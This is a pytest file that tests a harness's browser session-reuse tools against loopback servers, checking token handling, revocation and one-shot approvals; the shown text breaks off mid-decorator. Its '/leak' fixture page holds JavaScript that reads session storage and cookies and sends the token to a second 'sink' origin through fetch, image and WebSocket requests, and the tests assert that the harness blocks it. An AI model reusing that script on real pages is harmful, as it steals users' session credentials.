"""Real Chromium on loopback: session reuse as observed by the servers (design v5 §9, T-R*).

Expected values are the servers' request logs, not harness counters. Two stdlib servers on
127.0.0.1: origin A (the app) and origin B (an exfiltration sink that must stay silent).
"""

from __future__ import annotations

import contextlib
import json
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

import pytest
from test_browser_session import COOKIE, RUN, TOKEN, USER_ID, WORKER, published_context

from base_harness.config import Approval, PolicyConfig, ToolLimits
from base_harness.lineage_capabilities import SESSION_TOOL_NAMES
from base_harness.policy.guard import DefaultPolicyGuard
from base_harness.tools import DefaultToolExecutor, ToolRegistry
from base_harness.tools.browser_session import BrowserSessions
from base_harness.tools.builtin import default_tools
from base_harness.tools.builtin.common.browser_permissions import contains_secret_form
from base_harness.types import ToolCall, ToolContext, ToolStatus

pytest.importorskip("playwright.sync_api")

_SPA = """<script>
const s = JSON.parse(sessionStorage.getItem('app.session') || '{}');
window.authFetch = (path, opts) => fetch(path, Object.assign({}, opts || {}, {
  headers: Object.assign({Authorization: 'Bearer ' + s.accessToken}, (opts || {}).headers || {})
}));
</script>"""

PAGES = {
    "/app": _SPA + """<a href="/static-only">s</a><a href="/reload">r</a>
<a href="/leak">l</a><a href="/echo">e</a><a href="/logout">x</a>
<form action="/api/transfer" method="post"><input id=amount name=amount>
<button id=send type=submit>Send</button></form>
<script>authFetch('/api/me').then(r => r.json()).then(j => { document.title = j.id; });</script>""",
    "/static-only": """<form action="/api/other" method="post"><input name=x>
<button type=submit>Go</button></form><script src="/static.js"></script>""",
    "/reload": _SPA + """<form action="/api/r" method="post"><input name=r>
<button type=submit>R</button></form><script>
if (!sessionStorage.getItem('reloaded')) {
  authFetch('/api/me').then(() => { sessionStorage.setItem('reloaded', '1'); location.reload(); });
}</script>""",
    "/leak": _SPA + """<form action="/api/l" method="post"><input name=l>
<button type=submit>L</button></form><script>
const B = 'BORIGIN';
authFetch('/api/me');
const read = JSON.stringify({ss: sessionStorage.getItem('app.session'),
  ls: localStorage.length, c: document.cookie});
window.leakRead = read;
fetch(B + '/sink?d=' + encodeURIComponent(read)).catch(() => {});
new Image().src = B + '/img?d=' + encodeURIComponent(s.accessToken);
try { new WebSocket(B.replace('http', 'ws') + '/ws'); } catch (_) {}
fetch('/api/me?t=' + encodeURIComponent(s.accessToken)).catch(() => {});
fetch('/api/me', {headers: {'X-Token': s.accessToken}}).catch(() => {});
</script>""",
    "/echo": _SPA + """<script>authFetch('/api/me').then(() => authFetch('/api/echo'))
  .then(r => { window.echoStatus = r.status; });</script>""",
    "/parallel": _SPA + """<script>authFetch('/api/me'); authFetch('/api/me');</script>""",
    "/transfer": _SPA + """<input id=amount><button id=send>Send</button><script>
document.querySelector('#send').onclick = () => authFetch('/api/transfer', {method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({amount: document.querySelector('#amount').value})});
authFetch('/api/me');</script>""",
}
for _name, _target in (("/transfer-revoked", "/api/revoked"), ("/transfer-echo", "/api/echo-post")):
    PAGES[_name] = _SPA + f"""<input id=amount><button id=send>Send</button><script>
document.querySelector('#send').onclick = () => authFetch('{_target}', {{method: 'POST',
  headers: {{'Content-Type': 'application/json'}},
  body: JSON.stringify({{amount: document.querySelector('#amount').value}})}});
authFetch('/api/me');</script>"""
for _n in (1, 2, 3, 4):
    PAGES[f"/p{_n}"] = _SPA + f"""<form action="/api/p{_n}" method="post"><input name=v>
<button type=submit>P</button></form><script>authFetch('/api/me');</script>"""


class _Servers:
    def __init__(self) -> None:
        self.log: list[dict[str, Any]] = []
        self.on_api_me: Any = None
        self.api_me_count = 0
        # Held POST endpoints answer only once this is set (set at teardown at the latest).
        self.release = threading.Event()
        self.hold_s = 30.0
        self.a = self._start("A")
        self.b = self._start("B")
        self.origin_a = f"http://127.0.0.1:{self.a.server_port}"
        self.origin_b = f"http://127.0.0.1:{self.b.server_port}"

    def _start(self, name: str) -> ThreadingHTTPServer:
        servers = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *_args: Any) -> None:
                pass

            def _record(self, body: bytes = b"") -> None:
                servers.log.append({"origin": name, "method": self.command, "path": self.path,
                                    "headers": {k.lower(): v for k, v in self.headers.items()},
                                    "body": body})

            def _send(self, status: int, body: bytes, ctype: str = "text/html") -> None:
                self.send_response(status)
                self.send_header("content-type", ctype)
                self.send_header("content-length", str(len(body)))
                if status == 200 and ctype == "text/html":
                    self.send_header("set-cookie", "tracker=server-set-cookie; Path=/")
                self.end_headers()
                self.wfile.write(body)

            def _authorized(self) -> bool:
                return (self.headers.get("authorization") == "Bearer " + TOKEN
                        and f"sid={COOKIE}" in (self.headers.get("cookie") or ""))

            def do_GET(self) -> None:  # noqa: N802
                self._record()
                if name == "B":
                    self._send(200, b"ok")
                    return
                path = self.path.split("?", 1)[0]
                if path == "/api/me":
                    servers.api_me_count += 1
                    if servers.on_api_me is not None:
                        servers.on_api_me(servers.api_me_count)
                    if self._authorized():
                        self._send(200, json.dumps({"id": USER_ID}).encode(), "application/json")
                    else:
                        self._send(401, b"{}", "application/json")
                elif path == "/api/echo":
                    echoed = json.dumps({"auth": self.headers.get("authorization")}).encode()
                    self._send(200, echoed, "application/json")
                elif path == "/api/echo-cookie":  # reflects the session cookie it received
                    echoed = json.dumps({"cookie": self.headers.get("cookie")}).encode()
                    self._send(200, echoed, "application/json")
                elif path == "/static.js":
                    self._send(200, b"void 0;", "application/javascript")
                elif path in PAGES:
                    page = PAGES[path].replace("BORIGIN", servers.origin_b)
                    self._send(200, page.encode())
                else:
                    self._send(404, b"")

            def do_POST(self) -> None:  # noqa: N802
                body = self.rfile.read(int(self.headers.get("content-length", "0") or 0))
                self._record(body)
                ok = self._authorized()
                path = self.path.split("?", 1)[0]
                if path == "/api/held":  # the write lands; its response is held
                    servers.release.wait(servers.hold_s)
                    self._send(200 if ok else 401, b'{"ok": true}', "application/json")
                elif path == "/api/revoked":  # the server ended the session on this write
                    self._send(401, b"{}", "application/json")
                elif path == "/api/echo-post":  # the write's response reflects the bearer
                    echoed = json.dumps({"auth": self.headers.get("authorization")}).encode()
                    self._send(200, echoed, "application/json")
                else:
                    self._send(200 if ok else 401, b'{"ok": true}', "application/json")

        server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        return server

    def close(self) -> None:
        self.release.set()
        for server in (self.a, self.b):
            server.shutdown()
            server.server_close()

    def entries(self, origin: str) -> list[dict[str, Any]]:
        return [entry for entry in self.log if entry["origin"] == origin]


@pytest.fixture
def servers():
    s = _Servers()
    try:
        yield s
    finally:
        s.close()


def _setup(servers: _Servers, gets: list[str], **context: Any) -> dict[str, Any]:
    a, b = servers.origin_a, servers.origin_b
    policy = PolicyConfig(allowed_hosts=(a.split("//")[1], b.split("//")[1]))
    return _setup_with_policy(servers, policy, gets, **context)


def _setup_with_policy(servers: _Servers, policy: PolicyConfig, gets: list[str],
                       extra_gets: tuple[str, ...] | list[str] = (),
                       **context: Any) -> dict[str, Any]:
    a, b = servers.origin_a, servers.origin_b
    auth, traffic = published_context(a, **context)
    guard = DefaultPolicyGuard(policy, require_http_permissions=True)
    for url in [a + path for path in gets] + list(extra_gets):
        guard.grant_http_permission(Approval(f"get{url}", "http_request", "GET", url,
                                             max_calls=50))
    sessions = BrowserSessions(auth, traffic, policy, eligible_profiles={
        name: frozenset({"general"}) for name in SESSION_TOOL_NAMES})
    registry = ToolRegistry()
    registry.register_all(default_tools(
        traffic, ToolLimits(), auth_store=auth, browser_login_policy=policy,
        browser_e2e_guard=guard, browser_e2e_sessions=sessions,
        login_credentials={"account": __import__("base_harness.config", fromlist=["x"])
                           .CredentialReference("account", "alice", "pw-value-123", a)},
    ))
    executor = DefaultToolExecutor(registry, guard, ToolLimits(timeout_s=90),
                                   quiet_schema_tools=SESSION_TOOL_NAMES)
    return {"auth": auth, "traffic": traffic, "guard": guard, "sessions": sessions,
            "executor": executor, "a": a, "b": b}


def _run(h: dict[str, Any], name: str, args: dict[str, Any]):
    with h["sessions"].bind_worker(WORKER, "general"):
        return h["executor"].execute(ToolCall("c", name, args), ToolContext(WORKER, "c"))


def _secret_free(text: str) -> bool:
    return not contains_secret_form(text, [TOKEN, COOKIE])


def test_r1_r2_r7_session_discover_as_observed_by_the_servers(servers):
    h = _setup(servers, ["/app", "/static-only", "/reload", "/leak", "/echo", "/static.js",
                         "/api/me", "/api/echo"])
    a = h["a"]
    result = _run(h, "browser_e2e_session_discover", {
        "auth_context_id": "ctx-1", "url": a + "/app",
        "seed_urls": [a + "/static-only", a + "/reload", a + "/leak", a + "/echo"],
        "max_pages": 6,
    })
    assert result.status is ToolStatus.OK, result.content
    data = json.loads(result.content)
    assert data["auth_mode"] == "session" and data["session_unusable"] == ""
    pages = {p["page_url"]: p for p in data["pages"]}
    assert pages[a + "/app"]["authenticated"] is True
    assert pages[a + "/app"]["authenticated_request_count"] >= 1
    assert pages[a + "/static-only"]["authenticated"] is False
    assert pages[a + "/reload"]["authenticated"] is False  # same URL, new generation
    catalog = json.loads(_run(h, "browser_e2e_catalog", {"pending_only": False}).content)
    cataloged = {row["page_url"] for row in catalog["candidates"]}
    assert a + "/app" in cataloged
    assert not cataloged & {a + "/static-only", a + "/reload"}
    assert all(row["auth_mode"] == "session" and "credential_id" not in row
               for row in catalog["candidates"])
    # Server A: no POST at all, every authenticated API request carries the real bearer and
    # the store cookie, and nothing ever carried a sentinel in a URL or a custom header.
    log_a = servers.entries("A")
    assert not [e for e in log_a if e["method"] != "GET"]
    api = [e for e in log_a if e["path"].startswith("/api/me")]
    assert api and all(e["headers"].get("authorization") == "Bearer " + TOKEN for e in api)
    assert all("sid=" + COOKIE in e["headers"].get("cookie", "") for e in api)
    assert not [e for e in log_a if "?t=" in e["path"] or "x-token" in e["headers"]]
    assert not [e for e in log_a if "tracker=" in e["headers"].get("cookie", "")]
    for entry in log_a:
        auth_header = entry["headers"].get("authorization")
        assert auth_header in (None, "Bearer " + TOKEN)
        assert TOKEN not in entry["path"] and _secret_free(json.dumps(
            {k: v for k, v in entry["headers"].items() if k not in {"authorization", "cookie"}}))
    # Server B never heard from the page.
    assert servers.entries("B") == []
    # The echo endpoint reflected the bearer: the page received an empty 502 instead.
    assert data["withheld_response_count"] >= 1
    assert data["refused_request_count"] >= 2
    # Nothing the tool returned or stored carries a credential form.
    assert _secret_free(result.content) and _secret_free(json.dumps(catalog))


def test_r8_session_flow_sends_exactly_one_target_post_with_the_real_bearer(servers):
    h = _setup(servers, ["/transfer", "/api/me"])
    a = h["a"]
    h["guard"].grant_approval(Approval("target", "browser_e2e_flow", "POST",
                                       a + "/api/transfer", max_calls=1))
    result = _run(h, "browser_e2e_flow", {
        "method": "POST", "url": a + "/api/transfer", "action_page_url": a + "/transfer",
        "auth_context_id": "ctx-1", "resource_urls": [a + "/api/me"],
        "fields": [{"selector": "#amount", "value": "5"}],
        "action_submit_selector": "#send",
    })
    assert result.status is ToolStatus.OK, result.content
    data = json.loads(result.content)
    assert data["outcome"] == "completed" and data["login_observed"] is False
    assert data["auth_mode"] == "session" and data["target_status"] == 200
    assert result.approval_remaining == 0
    posts = [e for e in servers.entries("A") if e["method"] == "POST"]
    assert [e["path"] for e in posts] == ["/api/transfer"]  # zero login POSTs
    assert posts[0]["headers"]["authorization"] == "Bearer " + TOKEN
    assert json.loads(posts[0]["body"]) == {"amount": "5"}
    assert _secret_free(result.content)
    # The approval is spent: a second call is denied by the guard before the handler.
    again = _run(h, "browser_e2e_flow", {
        "method": "POST", "url": a + "/api/transfer", "action_page_url": a + "/transfer",
        "auth_context_id": "ctx-1", "action_submit_selector": "#send"})
    assert again.status is ToolStatus.BLOCKED
    assert len([e for e in servers.entries("A") if e["method"] == "POST"]) == 1


def test_r5_t7_revocation_mid_crawl_stops_every_later_credentialed_request(servers):
    h = _setup(servers, ["/p1", "/p2", "/p3", "/p4", "/api/me"])
    a = h["a"]
    signal: dict[str, int] = {}

    def on_api_me(count: int) -> None:
        if count == 3 and "at" not in signal:
            signal["at"] = len(servers.log)
            h["auth"].invalidate("ctx-1")

    servers.on_api_me = on_api_me
    result = _run(h, "browser_e2e_session_discover", {
        "auth_context_id": "ctx-1", "url": a + "/p1",
        "seed_urls": [a + "/p2", a + "/p3", a + "/p4"], "max_pages": 4,
    })
    assert result.status is ToolStatus.OK, result.content
    data = json.loads(result.content)
    assert data["session_lost"] is True and data["lost_reason"] == "revoked_or_expired"
    pages = {p["page_url"]: p for p in data["pages"]}
    assert pages[a + "/p1"]["authenticated"] and pages[a + "/p2"]["authenticated"]
    assert not pages.get(a + "/p3", {}).get("authenticated")
    assert a + "/p4" not in pages
    later = [e for e in servers.log[signal["at"]:] if e["headers"].get("authorization")]
    assert later == []  # nothing credentialed after the request that carried the signal
    catalog = json.loads(_run(h, "browser_e2e_catalog", {"pending_only": False}).content)
    assert {row["page_url"] for row in catalog["candidates"]} == {a + "/p1", a + "/p2"}


def test_r9_concurrent_authenticated_requests_are_aborted_and_counted(servers):
    """Design §3.2: one authenticated request in flight per call. Playwright 1.65.2 re-enters
    route handlers while one is inside route.fetch, so a parallel authenticated XHR is
    aborted (counted), never queued; the recall cost is pinned here."""
    h = _setup(servers, ["/parallel", "/api/me"])
    result = _run(h, "browser_e2e_session_discover",
                  {"auth_context_id": "ctx-1", "url": h["a"] + "/parallel", "max_pages": 1})
    data = json.loads(result.content)
    sent = [e for e in servers.entries("A") if e["path"] == "/api/me"]
    assert data["swapped_request_count"] + data["concurrent_aborted_count"] == 2
    assert len(sent) == data["swapped_request_count"] >= 1


def test_session_probe_aborts_the_action_post_and_records_the_transport(servers):
    h = _setup(servers, ["/app", "/api/me"])
    a = h["a"]
    found = _run(h, "browser_e2e_session_discover",
                 {"auth_context_id": "ctx-1", "url": a + "/app", "max_pages": 1})
    assert found.status is ToolStatus.OK, found.content
    rows = json.loads(_run(h, "browser_e2e_catalog", {"pending_only": True}).content)
    row = next(r for r in rows["candidates"] if r["kind"] == "form")
    wrong_url = _run(h, "browser_e2e_session_probe", {
        "auth_context_id": "ctx-1", "url": a + "/static-only",
        "candidate_id": row["candidate_id"], "fields": []})
    assert wrong_url.content == "Browser E2E probe rejected: E2EPreparationError"
    result = _run(h, "browser_e2e_session_probe", {
        "auth_context_id": "ctx-1", "url": a + "/app", "candidate_id": row["candidate_id"],
        "resource_urls": [a + "/api/me"],
        "fields": [{"selector": row["fields"][0]["selector"], "value": "7"}],
    })
    assert result.status is ToolStatus.OK, result.content
    data = json.loads(result.content)
    assert data["transport_verified"] is True and data["target_sent"] is False
    assert data["observed_target_url"] == a + "/api/transfer"
    assert data["auth_mode"] == "session"
    assert not [e for e in servers.entries("A") if e["method"] == "POST"]
    assert _secret_free(result.content)


def test_session_probe_returns_the_display_alias_not_the_private_username(servers):
    # A credential-reference login: the account ID is the operator's private username.
    username = "private-operator-user-20261211"
    h = _setup(servers, ["/app", "/api/me"], account=username, credential_reference_login=True)
    a = h["a"]
    alias = h["auth"].account_label(RUN, a, username)
    assert alias.startswith("account-") and username not in alias
    found = _run(h, "browser_e2e_session_discover",
                 {"auth_context_id": "ctx-1", "url": a + "/app", "max_pages": 1})
    assert found.status is ToolStatus.OK, found.content
    assert json.loads(found.content)["account_id"] == alias
    assert username not in found.content
    rows = _run(h, "browser_e2e_catalog", {"pending_only": True})
    row = next(r for r in json.loads(rows.content)["candidates"] if r["kind"] == "form")
    result = _run(h, "browser_e2e_session_probe", {
        "auth_context_id": "ctx-1", "url": a + "/app", "candidate_id": row["candidate_id"],
        "resource_urls": [a + "/api/me"],
        "fields": [{"selector": row["fields"][0]["selector"], "value": "7"}],
    })
    assert result.status is ToolStatus.OK, result.content
    data = json.loads(result.content)
    assert data["transport_verified"] is True and data["auth_mode"] == "session"
    assert data["account_id"] == alias
    assert username not in result.content
    # Paired allowed case: a non-reference login has no alias and keeps its account ID.
    assert h["auth"].account_label(RUN, a, "customer") == "customer"


def test_companion_status_under_session_reuse_carries_no_credential(servers):
    """A loopback companion on its own port unlocks the SPA; it never sees the session."""
    companion_log: list[dict[str, Any]] = []

    class Companion(BaseHTTPRequestHandler):
        def log_message(self, *_args: Any) -> None:
            pass

        def _reply(self) -> None:
            companion_log.append({"method": self.command, "path": self.path,
                                  "headers": {k.lower(): v for k, v in self.headers.items()}})
            self.send_response(200)
            self.send_header("access-control-allow-origin", self.headers.get("origin", "*"))
            self.send_header("access-control-allow-credentials", "true")
            self.send_header("access-control-allow-headers", "authorization, content-type")
            self.send_header("set-cookie", "companion=leaked; Path=/")
            self.send_header("content-type", "application/json")
            body = b'{"ready": true}'
            self.send_header("content-length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        do_GET = _reply  # noqa: N815
        do_OPTIONS = _reply  # noqa: N815

    companion = ThreadingHTTPServer(("127.0.0.1", 0), Companion)
    threading.Thread(target=companion.serve_forever, daemon=True).start()
    status_url = f"http://127.0.0.1:{companion.server_port}/status"
    PAGES["/gated"] = _SPA + f"""<form action="/api/g" method="post"><input name=g>
<button type=submit>G</button></form><script>
fetch('{status_url}?nonce=abcdefghijklmnop1234', {{credentials: 'include',
  headers: {{Authorization: 'Bearer ' + s.accessToken}}}})
  .then(r => r.json()).then(j => {{ if (j.ready) authFetch('/api/me'); }});
</script>"""
    try:
        a, port = servers.origin_a, companion.server_port
        policy = PolicyConfig(allowed_hosts=(a.split("//")[1], f"127.0.0.1:{port}"))
        h = _setup_with_policy(servers, policy, ["/gated", "/api/me"],
                               extra_gets=[status_url + "?nonce=abcdefghijklmnop1234"])
        result = _run(h, "browser_e2e_session_discover", {
            "auth_context_id": "ctx-1", "url": a + "/gated", "max_pages": 1,
            "companion_status_url": status_url,
        })
        assert result.status is ToolStatus.OK, result.content
        gets = [e for e in companion_log if e["method"] == "GET"]
        assert gets and all(e["path"] == "/status?nonce=abcdefghijklmnop1234" for e in gets)
        for entry in companion_log:
            assert "authorization" not in entry["headers"], entry["headers"]
            assert "cookie" not in entry["headers"], entry["headers"]
            assert _secret_free(json.dumps(entry))
        data = json.loads(result.content)
        assert data["companion_request_count"] >= 1
        page = data["pages"][0]
        assert page["authenticated"] is True  # the companion unlocked the app
        api = [e for e in servers.entries("A") if e["path"] == "/api/me"]
        assert api and all(e["headers"]["authorization"] == "Bearer " + TOKEN for e in api)
        assert not [e for e in servers.entries("A")
                    if "companion=" in e["headers"].get("cookie", "")]
        assert _secret_free(result.content)
    finally:
        PAGES.pop("/gated", None)
        companion.shutdown()
        companion.server_close()


@pytest.mark.parametrize(("page", "target", "state"), [
    ("/transfer-revoked", "/api/revoked", "session_lost"),
    ("/transfer-echo", "/api/echo-post", "withheld"),
])
def test_r2_8_session_loss_or_withheld_target_response_is_never_completed_evidence(
    servers, page: str, target: str, state: str,
):
    h = _setup(servers, [page, "/api/me"])
    a = h["a"]
    h["guard"].grant_approval(Approval("target", "browser_e2e_flow", "POST", a + target,
                                       max_calls=1))
    result = _run(h, "browser_e2e_flow", {
        "method": "POST", "url": a + target, "action_page_url": a + page,
        "auth_context_id": "ctx-1", "resource_urls": [a + "/api/me"],
        "fields": [{"selector": "#amount", "value": "5"}],
        "action_submit_selector": "#send",
    })
    data = json.loads(result.content)
    assert data["outcome"] == "indeterminate" and data["outcome"] != "completed"
    assert data["target_sent"] is True and data["failed_stage"] == "session"
    assert data["target_response_state"] == state
    if state == "session_lost":
        assert data["session_lost"] is True and data["lost_reason"] == "unauthorized_response"
    else:
        assert data["withheld_response_count"] >= 1
    posts = [e for e in servers.entries("A") if e["method"] == "POST"]
    assert [e["path"] for e in posts] == [target]  # sent once, never retried
    assert _secret_free(result.content)


def test_r2_5_a_tab_that_replaces_the_document_does_not_inherit_its_credit(servers):
    """Tab #t1 reveals a form in the credited document; tab #t2 reloads the page into a
    document that makes no authenticated request and only then shows form B."""
    PAGES["/tabs"] = _SPA + """<div id=panel></div>
<button id=t1 role=tab>A</button><button id=t2 role=tab>B</button><script>
const panel = document.querySelector('#panel');
if (sessionStorage.getItem('tab-reloaded')) {
  panel.innerHTML = '<form action="/api/tb" method="post"><input name=tabb>'
    + '<button type=submit>B</button></form>';
} else {
  authFetch('/api/me');
}
document.querySelector('#t1').onclick = () => { panel.innerHTML =
  '<form action="/api/ta" method="post"><input name=taba><button type=submit>A</button></form>'; };
document.querySelector('#t2').onclick = () => {
  sessionStorage.setItem('tab-reloaded', '1'); location.reload(); };
</script>"""
    try:
        h = _setup(servers, ["/tabs", "/api/me"])
        result = _run(h, "browser_e2e_session_discover",
                      {"auth_context_id": "ctx-1", "url": h["a"] + "/tabs", "max_pages": 1})
        assert result.status is ToolStatus.OK, result.content
        assert json.loads(result.content)["pages"][0]["authenticated"] is True
        catalog = json.loads(_run(h, "browser_e2e_catalog", {"pending_only": False}).content)
        names = {field.get("name") for row in catalog["candidates"] for field in row["fields"]}
        assert "taba" in names  # the credited document's own tab surface (allow pair)
        assert "tabb" not in names  # the replacement document earned no credit
    finally:
        PAGES.pop("/tabs", None)


def test_r2_7_session_flow_keeps_a_value_env_field_out_of_every_other_request(
    servers, monkeypatch,
):
    pin = "PIN-R2-482913"
    monkeypatch.setenv("HARNESS_E2E_PIN_R2", pin)
    PAGES["/transfer-pin"] = _SPA + """<input id=amount><button id=send>Send</button><script>
document.querySelector('#send').onclick = () => {
  const v = document.querySelector('#amount').value;
  authFetch('/api/me?pin=' + encodeURIComponent(v)).catch(() => {});
  authFetch('/api/transfer', {method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({confirm: true})});
};
authFetch('/api/me');</script>"""
    try:
        h = _setup(servers, ["/transfer-pin", "/api/me"])
        a = h["a"]
        h["guard"].grant_approval(Approval("target", "browser_e2e_flow", "POST",
                                           a + "/api/transfer", max_calls=1))
        result = _run(h, "browser_e2e_flow", {
            "method": "POST", "url": a + "/api/transfer", "action_page_url": a + "/transfer-pin",
            "auth_context_id": "ctx-1", "resource_urls": [a + "/api/me"],
            "fields": [{"selector": "#amount", "value_env": "HARNESS_E2E_PIN_R2"}],
            "action_submit_selector": "#send",
        })
        assert result.status is ToolStatus.OK, result.content
        data = json.loads(result.content)
        assert data["outcome"] == "completed" and data["refused_request_count"] >= 1
        log_a = servers.entries("A")
        posts = [e for e in log_a if e["method"] == "POST"]
        assert [e["path"] for e in posts] == ["/api/transfer"]
        # The submit carries no form of the value (a plaintext one would be withheld by the
        # verdict); the earlier GET that tried to carry it was refused before the network.
        assert json.loads(posts[0]["body"]) == {"confirm": True}
        others = [e for e in log_a if e["method"] != "POST"]
        assert not [e for e in others if contains_secret_form(
            json.dumps({"path": e["path"], "headers": e["headers"]}), [pin])]
        assert not contains_secret_form(result.content, [pin])
    finally:
        PAGES.pop("/transfer-pin", None)



def _flow(h: dict[str, Any], page: str, target: str, fields: list[dict[str, Any]],
          ) -> tuple[Any, dict[str, Any]]:
    a = h["a"]
    h["guard"].grant_approval(Approval("target", "browser_e2e_flow", "POST", a + target,
                                       max_calls=1))
    result = _run(h, "browser_e2e_flow", {
        "method": "POST", "url": a + target, "action_page_url": a + page,
        "auth_context_id": "ctx-1", "resource_urls": [a + "/api/me", a + "/api/echo-cookie"],
        "fields": fields, "action_submit_selector": "#send",
    })
    return result, json.loads(result.content)


def test_r3_1_a_refused_request_during_the_target_fetch_keeps_target_sent(servers):
    """R3-1: while the target POST waits in route.fetch, the page fires a request the gate
    refuses. Playwright re-enters the route handler; the target stays recorded as sent."""
    PAGES["/transfer-reenter"] = _SPA + """<input id=amount><button id=send>Send</button><script>
document.querySelector('#send').onclick = () => {
  authFetch('/api/held', {method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({amount: document.querySelector('#amount').value})});
  setTimeout(() => fetch('/api/me', {headers: {'X-Token': s.accessToken}}).catch(() => {}),
             300);
};
authFetch('/api/me');</script>"""
    servers.hold_s = 2.0
    try:
        h = _setup(servers, ["/transfer-reenter", "/api/me"])
        result, data = _flow(h, "/transfer-reenter", "/api/held",
                             [{"selector": "#amount", "value": "5"}])
        posts = [e for e in servers.entries("A") if e["method"] == "POST"]
        assert [e["path"] for e in posts] == ["/api/held"]  # the server received the write
        assert data["target_sent"] is True, result.content
        assert data["outcome"] == "completed" and data["refused_request_count"] >= 1
        assert not [e for e in servers.entries("A") if "x-token" in e["headers"]]
        assert _secret_free(result.content)
    finally:
        PAGES.pop("/transfer-reenter", None)


def test_r3_2_a_typed_session_cookie_never_unlocks_its_echo(servers, monkeypatch):
    """R3-2: a sensitive field whose value equals the session cookie must not exempt the
    cookie from the response screen."""
    monkeypatch.setenv("HARNESS_E2E_R3_COOKIE", COOKIE)
    PAGES["/transfer-cookie"] = _SPA + """<input id=amount><button id=send>Send</button><script>
document.querySelector('#send').onclick = () => {
  authFetch('/api/echo-cookie').then(r => r.text()).then(t => { window.echoed = t; })
    .finally(() => authFetch('/api/transfer', {method: 'POST',
      headers: {'Content-Type': 'application/json'}, body: JSON.stringify({confirm: true})}));
};
authFetch('/api/me');</script>"""
    try:
        h = _setup(servers, ["/transfer-cookie", "/api/me", "/api/echo-cookie"])
        result, data = _flow(h, "/transfer-cookie", "/api/transfer",
                             [{"selector": "#amount", "value_env": "HARNESS_E2E_R3_COOKIE"}])
        assert result.status is ToolStatus.OK, result.content
        echoes = [e for e in servers.entries("A") if e["path"] == "/api/echo-cookie"]
        assert echoes and "sid=" + COOKIE in echoes[0]["headers"]["cookie"]
        assert data["outcome"] == "completed" and data["withheld_response_count"] >= 1
        assert _secret_free(result.content)
    finally:
        PAGES.pop("/transfer-cookie", None)


def test_r3_4_a_target_whose_response_times_out_is_response_lost_not_session(servers):
    """R3-4: the target POST reached the server and its response never arrived in time:
    an indeterminate send, classified as a timeout, never session / not_delivered."""
    PAGES["/transfer-held"] = _SPA + """<input id=amount><button id=send>Send</button><script>
document.querySelector('#send').onclick = () => authFetch('/api/held', {method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({amount: document.querySelector('#amount').value})});
authFetch('/api/me');</script>"""
    try:
        h = _setup(servers, ["/transfer-held", "/api/me"])
        result, data = _flow(h, "/transfer-held", "/api/held",
                             [{"selector": "#amount", "value": "5"}])
        assert result.status is not ToolStatus.OK
        posts = [e for e in servers.entries("A") if e["method"] == "POST"]
        assert [e["path"] for e in posts] == ["/api/held"]  # dispatched exactly once
        assert data["outcome"] == "indeterminate" and data["target_sent"] is True
        assert data["failed_stage"] == "timeout", data
        assert data["target_response_state"] == "response_lost"
        assert data["session_lost"] is False and data["lost_reason"] == ""
        assert _secret_free(result.content)
    finally:
        PAGES.pop("/transfer-held", None)


def test_r3_5_a_three_character_value_env_is_kept_out_of_every_other_request(
    servers, monkeypatch,
):
    """R3-5: an explicitly sensitive value below every former floor is still screened on
    egress. The E2E verdict cannot attribute a value this short, so the target body is
    withheld (fail closed, existing verdict contract): nothing carrying it leaves."""
    tiny = "Qzx"
    monkeypatch.setenv("HARNESS_E2E_R3_TINY", tiny)
    PAGES["/transfer-tiny"] = _SPA + """<input id=amount><button id=send>Send</button><script>
document.querySelector('#send').onclick = () => {
  const v = document.querySelector('#amount').value;
  authFetch('/api/me?pin=' + encodeURIComponent(v)).catch(() => {}).finally(() =>
    authFetch('/api/transfer', {method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({confirm: true})}));
};
authFetch('/api/me');</script>"""
    try:
        h = _setup(servers, ["/transfer-tiny", "/api/me"])
        a = h["a"]
        h["guard"].grant_approval(Approval("target", "browser_e2e_flow", "POST",
                                           a + "/api/transfer", max_calls=1))
        # The page's query-carrying GET is approved, so only the gate's screen can stop it.
        h["guard"].grant_http_permission(Approval(
            "pin-get", "http_request", "GET", a + "/api/me?pin=" + tiny, max_calls=5))
        result = _run(h, "browser_e2e_flow", {
            "method": "POST", "url": a + "/api/transfer", "action_page_url": a + "/transfer-tiny",
            "auth_context_id": "ctx-1", "resource_urls": [a + "/api/me"],
            "fields": [{"selector": "#amount", "value_env": "HARNESS_E2E_R3_TINY"}],
            "action_submit_selector": "#send",
        })
        log_a = servers.entries("A")
        assert [e["path"] for e in log_a if e["path"].startswith("/api/me")] == ["/api/me"]
        assert not [e for e in log_a if "pin=" in e["path"] or e["method"] == "POST"]
        assert result.content == "Browser E2E flow blocked target request before send"
    finally:
        PAGES.pop("/transfer-tiny", None)



def test_r4_4_an_exception_before_the_target_dispatch_claims_no_send(servers, monkeypatch):
    """R4-4: the liveness read for the target POST raises before `route.fetch`; the flow
    must not report the write as transmitted (the server's log is the expected value)."""
    from base_harness.tools import browser_session

    original = browser_session.SessionGate.check

    def check(self: Any, url: str) -> Any:
        if url.endswith("/api/transfer"):
            raise RuntimeError("auth store unavailable")
        return original(self, url)

    monkeypatch.setattr(browser_session.SessionGate, "check", check)
    h = _setup(servers, ["/transfer", "/api/me"])
    a = h["a"]
    h["guard"].grant_approval(Approval("target", "browser_e2e_flow", "POST",
                                       a + "/api/transfer", max_calls=1))
    result = _run(h, "browser_e2e_flow", {
        "method": "POST", "url": a + "/api/transfer", "action_page_url": a + "/transfer",
        "auth_context_id": "ctx-1", "resource_urls": [a + "/api/me"],
        "fields": [{"selector": "#amount", "value": "5"}], "action_submit_selector": "#send",
    })
    assert not [e for e in servers.entries("A") if e["method"] == "POST"]
    assert result.status is not ToolStatus.OK
    assert '"target_sent": true' not in result.content, result.content
    assert "indeterminate" not in result.content, result.content
    assert _secret_free(result.content)


@pytest.mark.parametrize(("mode", "stage"), [
    ("fulfill_error", "timeout"),      # the renderer refuses the response; page stays live
    ("close_before", "target_response"),  # the page is closed (harness path) mid-handoff
    ("close_after", "target_response"),   # fulfil returned normally, then the page closed
